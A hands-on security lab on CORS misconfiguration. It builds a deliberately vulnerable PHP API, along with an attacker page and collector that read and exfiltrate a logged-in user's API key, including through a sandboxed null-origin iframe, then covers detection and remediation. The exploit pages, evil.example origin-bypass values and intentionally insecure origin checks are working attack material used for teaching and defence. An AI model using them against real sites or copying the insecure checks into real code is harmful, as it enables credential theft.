# Lab: CORS Misconfiguration

Stand up an API that echoes back whatever `Origin` asks for, then read a logged-in user's account data out of it from a page on a different origin — and find out why the same trick through a sandboxed iframe needs a second mistake as well.

> [!warning] Authorized use only
> Run this only against the disposable targets described below, on an isolated host. Both containers
> bind to 127.0.0.1. The exploit page in step 5 exfiltrates a session-authenticated response to a
> collector you control; run it against your own lab API and nothing else.

**Module:** Crypto-and-Configuration · **Target:** self-built PHP 8.2.33 API and attacker page (`php:8.2-cli`), exploited from Chromium 151 · **Difficulty:** Intermediate · **Time:** ~55 min · **OWASP:** A05:2021

> [!info] Provenance — this lab was executed
> The API and the attacker page are printed in full below, so the lab is reproducible without an
> external target. Every response header, `curl` output, browser result and collector log line was
> captured on the authoring host: the API on `127.0.0.1:8085`, the attacker origin on
> `127.0.0.1:8086`, and the browser steps driven through a real Chromium reporting
> `Chrome/151.0.0.0` in its user agent. **Browser behaviour is versioned** — the SameSite result in
> step 7 in particular is what that engine did on that day, and you should confirm it against your
> own browser rather than quoting this note.

## Objective

Read another user's authenticated API response from JavaScript running on a site you control. You
will confirm the misconfiguration from the command line first — because that is where the evidence
for the report comes from — then build the exploit page that actually steals the data, then push
into the three variants that catch out testers: an "allow-list" that is really a `startsWith` check,
the `null` origin reachable from a sandboxed iframe, and the point at which `SameSite` stops the
attack even though CORS allowed it. The proof is the string
`ak_live_c0rs_9f2b7c41a8de4d0e` — an API key belonging to a logged-in user — appearing in the
attacker's own server log.

## Prerequisites

Knowledge:

- The same-origin policy: what it protects, and what "origin" means (scheme, host, **port**) — see
  [[Same-Origin-Policy]].
- CORS as a *relaxation* of that policy rather than a security control in its own right —
  [[Cross-Origin-Resource-Sharing-(CORS)]].
- `SameSite` cookie semantics, and the distinction between **same-origin** and **same-site** —
  [[Cookie-Attributes]] and [[SameSite-Cookie-Bypass]]. Step 7 turns on that distinction exactly.
- Why this is not CSRF: [[Cross-site-Request-Forgery-(CSRF-XSRF)]] and
  [[CSRF-in-JSON-and-CORS-Contexts]]. CSRF writes blind; this reads.

Tooling:

- Docker, `curl`, and a Chromium- or Firefox-based browser with developer tools.
- **Not required:** Burp Suite. Header inspection is one `curl -D -` and the exploit is a page you
  write yourself. Burp's CORS scanner checks are documented in [[Analyse-HTTP-Response-Security-Headers]];
  Burp is not installed on the authoring host.

## Environment Setup

```bash
ss -tlnp | grep -E ':(8085|8086)\b' || echo 'both free'
```

The API. Four endpoints, each with a different origin check, so you can compare them side by side:

```php
<?php
// cors-lab API — deliberately misconfigured. Local use only.
$path   = parse_url($_SERVER['REQUEST_URI'], PHP_URL_PATH);
$origin = $_SERVER['HTTP_ORIGIN'] ?? null;

// --- the misconfiguration -------------------------------------------------
// Whatever origin asked, gets allowed — and credentials are allowed with it.
function reflect_origin(?string $origin) {
    if ($origin !== null) {
        header("Access-Control-Allow-Origin: $origin");
        header("Access-Control-Allow-Credentials: true");
        header("Vary: Origin");
    }
}

// --- a naive "allowlist" that is really a substring test -------------------
function prefix_origin(?string $origin) {
    if ($origin !== null && str_starts_with($origin, 'http://127.0.0.1:8085')) {
        header("Access-Control-Allow-Origin: $origin");
        header("Access-Control-Allow-Credentials: true");
        header("Vary: Origin");
    }
}

// --- a correct allowlist ---------------------------------------------------
function allowlist_origin(?string $origin) {
    $allowed = ['http://127.0.0.1:8085'];
    if ($origin !== null && in_array($origin, $allowed, true)) {
        header("Access-Control-Allow-Origin: $origin");
        header("Access-Control-Allow-Credentials: true");
        header("Vary: Origin");
    }
}

$sessions = ['sess-8f2b7c41' => 'wiener'];

function account(string $user): string {
    return json_encode([
        'username' => $user,
        'email'    => "$user@example.invalid",
        'apiKey'   => 'ak_live_c0rs_9f2b7c41a8de4d0e',
        'balance'  => 3141.59,
    ], JSON_PRETTY_PRINT);
}

if ($path === '/login' || $path === '/login-none') {
    $opts = ['path' => '/', 'httponly' => true];
    if ($path === '/login-none') { $opts['samesite'] = 'None'; $opts['secure'] = true; }
    setcookie('session', 'sess-8f2b7c41', $opts);
    header('Content-Type: text/plain');
    echo "logged in as wiener\n";
    exit;
}

if (in_array($path, ['/api/account', '/api/account-prefix', '/api/account-null', '/api/account-safe'], true)) {
    if ($path === '/api/account')        reflect_origin($origin);
    if ($path === '/api/account-prefix') prefix_origin($origin);
    if ($path === '/api/account-null') {
        if ($origin !== null) {
            header("Access-Control-Allow-Origin: $origin");   // 'null' is reflected verbatim
            header("Access-Control-Allow-Credentials: true");
            header("Vary: Origin");
        }
    }
    if ($path === '/api/account-safe')   allowlist_origin($origin);

    if ($_SERVER['REQUEST_METHOD'] === 'OPTIONS') { http_response_code(204); exit; }

    $sid = $_COOKIE['session'] ?? '';
    header('Content-Type: application/json');
    if (!isset($sessions[$sid])) { http_response_code(401); echo '{"error":"not authenticated"}'; exit; }
    echo account($sessions[$sid]), "\n";
    exit;
}

header('Content-Type: text/html');
echo "<h1>cors-lab API</h1><p>POST /login, then GET /api/account</p>\n";
```

The attacker's site — a page that looks harmless and a collector that keeps what it steals:

```php
<?php
$path = parse_url($_SERVER['REQUEST_URI'], PHP_URL_PATH);

if ($path !== '/' && $path !== '/collect' && is_file(__DIR__ . $path)) {
    return false;   // let the built-in server serve the file
}

if ($path === '/collect') {
    file_put_contents('/app/loot.txt', file_get_contents('php://input') . "\n", FILE_APPEND);
    header('Content-Type: text/plain');
    echo "ok\n";
    exit;
}

header('Content-Type: text/html; charset=utf-8');
?>
<!doctype html>
<title>Free cat pictures</title>
<h1>Loading your free cat pictures…</h1>
<script>
const API = 'http://127.0.0.1:8085/api/account';

fetch(API, { credentials: 'include' })
  .then(r => r.text())
  .then(body => {
      document.body.insertAdjacentHTML('beforeend',
        '<pre id="loot">' + body.replace(/</g, '&lt;') + '</pre>');
      return fetch('/collect', { method: 'POST', body: body });
  })
  .catch(e => {
      document.body.insertAdjacentHTML('beforeend',
        '<pre id="loot">BLOCKED: ' + e + '</pre>');
  });
</script>
```

```bash
mkdir -p /tmp/awast-labs/cors-lab/api /tmp/awast-labs/cors-lab/evil
cd /tmp/awast-labs/cors-lab
# save the two blocks above as api/index.php and evil/index.php, then:

docker run -d --name cors-api  -v /tmp/awast-labs/cors-lab/api:/app  -w /app \
  -p 127.0.0.1:8085:80 php:8.2-cli php -S 0.0.0.0:80 index.php
docker run -d --name cors-evil -v /tmp/awast-labs/cors-lab/evil:/app -w /app \
  -p 127.0.0.1:8086:80 php:8.2-cli php -S 0.0.0.0:80 index.php
sleep 2
curl -s -D - http://127.0.0.1:8085/login | grep -iE '^set-cookie|logged'
```

```text
Set-Cookie: session=sess-8f2b7c41; path=/; HttpOnly
logged in as wiener
```

Two origins, both on `127.0.0.1`, differing only in port. That is enough to be **cross-origin** —
the origin tuple includes the port — which is what makes the CORS demonstration work. It is *not*
enough to be cross-**site**, which is what makes step 7 interesting.

## Walkthrough

### 1. Confirm the endpoint is worth attacking

Two things have to be true before a CORS misconfiguration matters: the response must contain
something sensitive, and access to it must depend on an ambient credential.

```bash
curl -s -H 'Cookie: session=sess-8f2b7c41' http://127.0.0.1:8085/api/account
curl -s -o /dev/null -w 'no cookie -> %{http_code}\n' http://127.0.0.1:8085/api/account
```

```text
{
    "username": "wiener",
    "email": "wiener@example.invalid",
    "apiKey": "ak_live_c0rs_9f2b7c41a8de4d0e",
    "balance": 3141.59
}
no cookie -> 401
```

Sensitive data, gated by a cookie the browser attaches automatically. If the endpoint were public,
a permissive CORS policy would be a hygiene note and nothing more — which is exactly the
distinction that decides the severity of this finding.

### 2. Send an `Origin` and read the response headers

This is the whole test, and it is one request:

```http
GET /api/account HTTP/1.1
Host: 127.0.0.1:8085
Origin: http://evil.example
Cookie: session=sess-8f2b7c41
```

```bash
curl -s -D - -o /dev/null \
  -H 'Origin: http://evil.example' \
  -H 'Cookie: session=sess-8f2b7c41' \
  http://127.0.0.1:8085/api/account | grep -iE 'access-control|vary'
```

```text
Access-Control-Allow-Origin: http://evil.example
Access-Control-Allow-Credentials: true
Vary: Origin
```

Both halves of the misconfiguration are present, and it is the *combination* that is exploitable:

- `Access-Control-Allow-Origin` echoes back an origin the server has never heard of. Reflection is
  functionally equivalent to "allow everything" — except that…
- …`Access-Control-Allow-Credentials: true` says cookies may be sent **and** the response may be
  read. Per MDN, the wildcard `Access-Control-Allow-Origin: *` is rejected outright by browsers when
  credentials are included; that restriction exists precisely to stop this, and reflection is the
  workaround developers reach for when the wildcard "stops working".

Test the empty case too. An origin the server does *not* reflect produces no CORS headers at all,
and the browser then blocks the read regardless of what the body contains.

`Vary: Origin` is correct and important, though it is a cache-correctness control rather than a
security one: without it, a shared cache can store the response generated for one origin and serve
it to another. See [[Cache-Control-for-Sensitive-Responses]].

### 3. Defeat the prefix "allow-list"

The most common half-fix is to compare the origin against a known string with `startsWith`, `indexOf`
or a regex missing its anchors. Both ends of the origin are attacker-controlled, so both ends can be
extended:

```bash
curl -s -D - -o /dev/null \
  -H 'Origin: http://127.0.0.1:8085.evil.example' \
  -H 'Cookie: session=sess-8f2b7c41' \
  http://127.0.0.1:8085/api/account-prefix | grep -i 'access-control'
```

```text
Access-Control-Allow-Origin: http://127.0.0.1:8085.evil.example
Access-Control-Allow-Credentials: true
```

`http://127.0.0.1:8085.evil.example` starts with the allowed string and is a completely different
host — one an attacker registers. The mirror-image bug is a *suffix* check
(`endsWith('example.com')`), defeated by `https://notexample.com` or `https://evil-example.com`, and
an unanchored regex like `/example\.com/` is defeated by both plus `https://example.com.evil.net`
and `https://evilexample.com` for good measure.

The rule: an origin is an opaque token to be compared for **exact equality against a fixed list**.
Never parse it, never pattern-match it, never build it.

### 4. Watch it work in a browser

Log in first, so the browser holds the session cookie:

```text
http://127.0.0.1:8085/login
```

Then visit the attacker page:

```text
http://127.0.0.1:8086/
```

Read the `#loot` element it appends. Captured from the live browser (Chromium 151):

```text
{
    "username": "wiener",
    "email": "wiener@example.invalid",
    "apiKey": "ak_live_c0rs_9f2b7c41a8de4d0e",
    "balance": 3141.59
}
```

A page on `127.0.0.1:8086` read a response that the same-origin policy exists to prevent it from
reading. Two details worth stopping on:

- `credentials: 'include'` is required. Without it `fetch` sends no cookie, the API returns 401, and
  a tester who forgets the option will conclude the endpoint is safe. This is the most common
  false negative in CORS testing.
- The cookie is `HttpOnly`. That attribute stops JavaScript from *reading* the cookie and does
  nothing to stop the browser from *sending* it. `HttpOnly` is not a defence here.

### 5. Exfiltrate

Reading it in the victim's tab is a demonstration; sending it to yourself is the finding. The page
already does it — `fetch('/collect', {method:'POST', body})` — and the collector keeps it:

```bash
docker exec cors-evil cat /app/loot.txt
```

```text
{
    "username": "wiener",
    "email": "wiener@example.invalid",
    "apiKey": "ak_live_c0rs_9f2b7c41a8de4d0e",
    "balance": 3141.59
}
```

The API key is now on the attacker's server. Note what was *not* needed: no XSS on the target
origin, no malware, no interaction beyond loading a page. Anyone who is logged in and clicks a link
is compromised for as long as their session lasts.

In a real assessment, keep the collector under your control and inside scope, delete the captured
data when the engagement closes, and record what you retrieved — see [[Web-Pentest-Report-Writing]].
Exfiltrating live customer data to prove a point is how a test becomes an incident.

### 6. Confirm a correct allow-list stops it

`/api/account-safe` compares the origin for exact equality against a fixed array:

```bash
curl -s -D - -o /dev/null \
  -H 'Origin: http://evil.example' \
  -H 'Cookie: session=sess-8f2b7c41' \
  http://127.0.0.1:8085/api/account-safe | grep -i 'access-control' || echo '(no CORS headers emitted)'
```

```text
(no CORS headers emitted)
```

Point the exploit page at that endpoint and the browser refuses the read. Captured from the same
browser:

```text
BLOCKED: TypeError: Failed to fetch
```

That opaque `TypeError` is what a blocked cross-origin `fetch` looks like from script — deliberately
uninformative, so the page learns nothing about the response it was not allowed to see. Note the
request **was still sent** and the server still processed it; CORS restricts *reading the response*,
not *making the request*. That is why CORS is not a substitute for CSRF protection on state-changing
endpoints.

### 7. The `null` origin, and the second mistake it needs

`null` is a real value of the `Origin` header, sent by sandboxed iframes, `data:` URLs, redirected
cross-origin requests and some local-file contexts. Reflecting it is common — often because someone
wrote `if ($origin) { … }` and `null` is a non-empty string — and it is dangerous because **any**
page can obtain a `null` origin on demand by creating a sandboxed iframe.

```bash
curl -s -D - -o /dev/null -H 'Origin: null' \
  -H 'Cookie: session=sess-8f2b7c41' \
  http://127.0.0.1:8085/api/account-null | grep -i 'access-control'
```

```text
Access-Control-Allow-Origin: null
Access-Control-Allow-Credentials: true
```

The exploit page that produces a `null` origin:

```html
<!doctype html>
<title>null-origin exfil</title>
<pre id="out">waiting…</pre>
<iframe style="display:none" sandbox="allow-scripts" srcdoc="
<script>
fetch('http://127.0.0.1:8085/api/account-null', {credentials:'include'})
  .then(r =&gt; r.text())
  .then(t =&gt; parent.postMessage(t, '*'))
  .catch(e =&gt; parent.postMessage('BLOCKED: ' + e, '*'));
&lt;/script&gt;"></iframe>
<script>
window.addEventListener('message', e => {
  document.getElementById('out').textContent = e.data;
  fetch('/collect', {method:'POST', body: 'NULL-ORIGIN: ' + e.data});
});
</script>
```

`sandbox="allow-scripts"` without `allow-same-origin` gives the frame an **opaque** origin, which
serialises to `null` in the `Origin` header. Loaded in the browser with the session established at
`/login`, the result was:

```text
{"error":"not authenticated"}
```

Read that carefully, because it is the most instructive result in the lab. The CORS check
**passed** — a network error would have produced `TypeError: Failed to fetch`, and instead the page
received a readable JSON body. What failed is that the cookie was not sent, so the API answered 401.

The cause is `SameSite`. The cookie set by `/login` has no `SameSite` attribute, and Chromium
defaults such cookies to `Lax`. The attacker page on `127.0.0.1:8086` and the API on
`127.0.0.1:8085` are the **same site** — a site is the registrable domain, and ports are not part of
it — which is why the ordinary exploit in step 4 was allowed to carry the cookie. The sandboxed
frame's origin is opaque, so the request is treated as cross-site and the `Lax` cookie is withheld.

Establish the session with a cookie that opts out, and the same page succeeds:

```text
http://127.0.0.1:8085/login-none      →  Set-Cookie: session=…; path=/; secure; HttpOnly; SameSite=None
```

```text
{
    "username": "wiener",
    "email": "wiener@example.invalid",
    "apiKey": "ak_live_c0rs_9f2b7c41a8de4d0e",
    "balance": 3141.59
}
```

Full exfiltration through a `null` origin. Three notes on accuracy, because this step is
browser-version-dependent and easy to get wrong in a report:

- This is **Chromium 151** behaviour, observed on the authoring host. `SameSite` defaults have
  changed over time and differ between engines; confirm it in the browser and version your client
  actually uses rather than quoting this note.
- `Secure` cookies work here over plain `http://` only because Chromium treats `127.0.0.1` and
  `localhost` as trustworthy origins. On any real target, `SameSite=None` requires HTTPS.
- The conclusion to draw is not "CORS is safe because SameSite exists". It is that **a permissive
  CORS policy and a permissive cookie policy are two findings that multiply**, and that plenty of
  real applications set `SameSite=None` deliberately so that a third-party SDK or an embedded
  widget keeps working. See [[SameSite-Cookie-Bypass]].

### 8. What else to check on a CORS endpoint

The reflection test is the headline; these are the ones that fill out the finding:

- **Which methods and headers are allowed.** A permissive `Access-Control-Allow-Methods` including
  `PUT` or `DELETE`, plus `Access-Control-Allow-Headers: *`, turns a read into a write.
- **How the preflight behaves.** Some servers apply the origin check on `OPTIONS` and forget it on
  the actual request, or vice versa. Test both.
- **Scheme downgrade.** An `https://` API reflecting `http://` versions of its own origin lets a
  network attacker on the plaintext side read responses.
- **Subdomain trust.** `https://*.example.com` in an allow-list means every subdomain — including
  the forgotten marketing host, and any subdomain an attacker can take over — can read the API.
- **`Access-Control-Expose-Headers`**, which decides which response headers script may read; an
  exposed `Authorization` or a token-bearing custom header is a finding on its own.
- **The legacy siblings.** Flash and Silverlight are gone, but `crossdomain.xml` and
  `clientaccesspolicy.xml` files are still deployed and still parsed by things — see
  [[Cross-Domain-Policy-Files]].
- **`postMessage` handlers**, which are the same trust decision made in JavaScript instead of in a
  header, and are wrong at least as often — [[postMessage-Vulnerabilities]].

## Expected Result

> [!success] Proof of exploitation
> `curl -H 'Origin: http://evil.example' …/api/account` returns
> `Access-Control-Allow-Origin: http://evil.example` together with
> `Access-Control-Allow-Credentials: true`. Loading `http://127.0.0.1:8086/` in a browser that holds
> the `session` cookie causes the page to render the victim's account JSON — including
> `"apiKey": "ak_live_c0rs_9f2b7c41a8de4d0e"` — and `docker exec cors-evil cat /app/loot.txt` shows
> the same JSON on the attacker's server. Against `/api/account-safe` the same page instead prints
> `BLOCKED: TypeError: Failed to fetch`.

## Detection

| Source | Signal |
| --- | --- |
| Web server / API access log | The `Origin` header is the whole signal and the default log formats **do not record it**. Add `%{Origin}i` to the Apache `LogFormat`, or `$http_origin` in nginx, before you need it. With it, a request whose `Origin` is not in your allow-list — but which you answered anyway — is a precise indicator. |
| Reflected-header alerting | Cheap and effective: alert whenever an outgoing `Access-Control-Allow-Origin` is a value that is not on the configured list. This catches the misconfiguration itself rather than the attack, which is the better place to spend the effort. |
| `Origin: null` | Should essentially never appear against a first-party API. Log and alert on it; it is a one-line rule with a near-zero false-positive rate. |
| Session anomaly detection | The exfiltration request comes from the *victim's* browser, IP and user agent, so it looks entirely legitimate. The visible consequence is the **stolen credential being used later**, from somewhere else — which is why binding API keys to a source and monitoring their use matters more than trying to spot the theft. |
| Attacker-side artefacts | The collector log is the only place the data provably exists. During a real test that log is evidence and must be handled accordingly. |
| Browser-side telemetry (CSP reporting) | `connect-src` in a Content Security Policy on *your* site constrains where your pages may talk to; it does nothing about a third-party page talking to your API. Do not expect [[Content-Security-Policy]] to mitigate this — the report-only mode is still useful for spotting your own unexpected calls. |

What a defender would **not** see: anything unusual in the request itself, apart from the `Origin`
header most deployments discard. The method is `GET`, the cookie is the real user's, the path is a
legitimate endpoint, the response is a normal 200. If the `Origin` header is not logged there is
**no record of the attack at all** — and that is the single most actionable takeaway in this section.

## Remediation

```php
<?php
// Corrected implementation.
//
// 1. Compare the Origin for EXACT equality against a fixed list. No parsing,
//    no startsWith, no regex, no string building.
$allowed = [
    'https://app.example.com',
    'https://admin.example.com',
];

$origin = $_SERVER['HTTP_ORIGIN'] ?? null;

if ($origin !== null && in_array($origin, $allowed, true)) {
    header('Access-Control-Allow-Origin: ' . $origin);
    header('Access-Control-Allow-Credentials: true');
    header('Access-Control-Allow-Methods: GET, POST');
    header('Access-Control-Allow-Headers: Content-Type, X-Requested-With');
    header('Access-Control-Max-Age: 600');
    // 2. Always Vary on Origin so a shared cache cannot serve one origin's
    //    response to another.
    header('Vary: Origin');
}
// 3. If the origin is not allowed, emit NOTHING. Do not echo it, do not send
//    a wildcard, do not "helpfully" fall back.

// 4. Preflight ends here.
if ($_SERVER['REQUEST_METHOD'] === 'OPTIONS') { http_response_code(204); exit; }
```

Defence in depth, in priority order:

1. **Exact-match allow-list, or no CORS headers at all.** Most APIs do not need CORS; the ones that
   do usually need it for two origins. Reflection is never correct.
2. **Never combine a reflected or wildcard origin with `Access-Control-Allow-Credentials: true`.**
   If the data is public, drop the credentials flag and the finding disappears. If it is not public,
   the origin list must be explicit.
3. **Never reflect `null`.** Add it to a deny-list even if your allow-list already excludes it,
   because `if ($origin)` is truthy for the string `null`.
4. **Set `SameSite` on session cookies** — `Lax` at minimum, `Strict` where the flow allows — plus
   `Secure` and `HttpOnly`. Step 7 showed the two policies multiplying; fixing either one breaks the
   chain, and you should fix both.
5. **Prefer a bearer token in an `Authorization` header over an ambient cookie** for APIs. A
   credential the browser does not attach automatically cannot be borrowed by a third-party page at
   all, which removes the class rather than constraining it.
6. **Constrain methods and headers**, and do not expose response headers you do not need script to
   read.
7. **Set `Vary: Origin`** on every response whose content or headers depend on it, and mark
   authenticated responses uncacheable by shared caches.
8. **Test the policy in CI.** A three-line check that asserts `Origin: https://evil.example` gets no
   `Access-Control-Allow-Origin` back is enough to stop this ever regressing.

The tempting-but-wrong fixes: reflecting the origin "only for our own subdomains" via a `str_ends_with`
or regex check (step 3 defeats the family); relying on `HttpOnly` (it does not stop the cookie being
*sent*); and relying on CSRF tokens (they protect writes, and this is a read).

## Cleanup

```bash
docker rm -f cors-api cors-evil
rm -rf /tmp/awast-labs/cors-lab
```

Clear the `session` cookie for `127.0.0.1` from the browser you used — it is scoped to the host, not
the port, so it will be sent to anything else you run on `127.0.0.1`. Delete `loot.txt` if you have
not already; the whole point of the file is that it contains data that should not be there.

## Troubleshooting

| Symptom | Cause | Fix |
| --- | --- | --- |
| The exploit page prints `{"error":"not authenticated"}` | The browser did not send the cookie | Visit `/login` on the API origin first; check `credentials: 'include'` is present |
| The exploit page prints `BLOCKED: TypeError: Failed to fetch` | No CORS headers were returned, or you are pointed at `/api/account-safe` | Check the endpoint in `const API`; confirm the headers with `curl -D -` first |
| `curl` shows the CORS headers but the browser still blocks | The browser is applying a rule `curl` does not — most often a preflight failure or a mixed-content block | Open DevTools → Network, read the failed request's Console message; it names the exact rule |
| The `null`-origin page shows nothing at all | `postMessage` never fired because the frame's script threw | Check the Console for the frame; remember `srcdoc` requires the inner `<script>` tags to be HTML-escaped |
| `SameSite=None` cookie is not set | The browser rejects `SameSite=None` without `Secure`, and `Secure` without a trustworthy origin | Use `127.0.0.1` or `localhost`, which Chromium treats as trustworthy; on a real host use HTTPS |
| Both containers start but one 404s everything | The router script must be the last argument to `php -S` | Re-run with `php -S 0.0.0.0:80 index.php` |
| `docker: port is already allocated` | 8085 or 8086 in use | Pick free ports and update every URL, including `const API` in the exploit page |

## References

- [MDN — `Access-Control-Allow-Credentials`](https://developer.mozilla.org/en-US/docs/Web/HTTP/Reference/Headers/Access-Control-Allow-Credentials) — documents that credentials cannot be combined with `Access-Control-Allow-Origin: *`, the restriction reflection is used to work around.
- [MDN — Cross-Origin Resource Sharing (CORS)](https://developer.mozilla.org/en-US/docs/Web/HTTP/Guides/CORS) — the header set, preflight rules, and `Access-Control-Expose-Headers`.
- [WHATWG — Fetch Standard, §3 HTTP extensions](https://fetch.spec.whatwg.org/#http-extensions) — the normative CORS protocol, including the handling of the `null` origin.
- [MDN — `Set-Cookie` `SameSite` attribute](https://developer.mozilla.org/en-US/docs/Web/HTTP/Reference/Headers/Set-Cookie#samesitesamesite-value) — the `Lax` default and the `None; Secure` requirement behind step 7.
- [MDN — `<iframe> sandbox`](https://developer.mozilla.org/en-US/docs/Web/HTML/Reference/Elements/iframe#sandbox) — why omitting `allow-same-origin` produces an opaque origin.
- [OWASP Cheat Sheet Series — HTML5 Security Cheat Sheet, Cross-Origin Resource Sharing](https://cheatsheetseries.owasp.org/cheatsheets/HTML5_Security_Cheat_Sheet.html) — the allow-list guidance the Remediation section follows.
- [OWASP Web Security Testing Guide — Testing Cross Origin Resource Sharing](https://owasp.org/www-project-web-security-testing-guide/) — the methodology behind steps 2, 3 and 7.
- [CWE-942: Permissive Cross-domain Policy with Untrusted Domains](https://cwe.mitre.org/data/definitions/942.html) and [CWE-346: Origin Validation Error](https://cwe.mitre.org/data/definitions/346.html) — the weakness classes. MITRE maps CWE-346 to A07:2021; this lab is filed under A05:2021 Security Misconfiguration because the defect is a deployed header policy.

## Related

- [[Cross-Origin-Resource-Sharing-(CORS)]] — the technique note this lab puts into practice.
- [[Same-Origin-Policy]] — the rule CORS relaxes, and what "origin" means in step 1.
- [[Cookie-Attributes]] — `SameSite`, `Secure` and `HttpOnly`, all three of which appear in step 7.
- [[SameSite-Cookie-Bypass]] — why the same-site/same-origin distinction decided the outcome of the null-origin attack.
- [[CSRF-in-JSON-and-CORS-Contexts]] — the write-side sibling of this read attack.
- [[Cross-site-Request-Forgery-(CSRF-XSRF)]] — why CORS is not a CSRF defence, as step 6 demonstrates.
- [[Cross-Domain-Policy-Files]] — the legacy `crossdomain.xml` equivalent of this misconfiguration.
- [[postMessage-Vulnerabilities]] — the same origin-trust decision made in JavaScript.
- [[Cross-Origin-Isolation-Headers]] — COOP, COEP and CORP, the newer controls that partition an origin's resources.
- [[Cache-Control-for-Sensitive-Responses]] — why `Vary: Origin` and cache directives belong in the same review.
- [[HTTP-Security-Response-Headers]] — where the CORS headers sit among the rest of the response policy.
- [[Analyse-HTTP-Response-Security-Headers]] — the header review this lab is one item of.
- [[XS-Leaks]] — what an attacker can still infer when CORS correctly blocks the read.
- [[Lab-Juice-Shop-XSS-and-CSP]] — the neighbouring browser-policy lab.
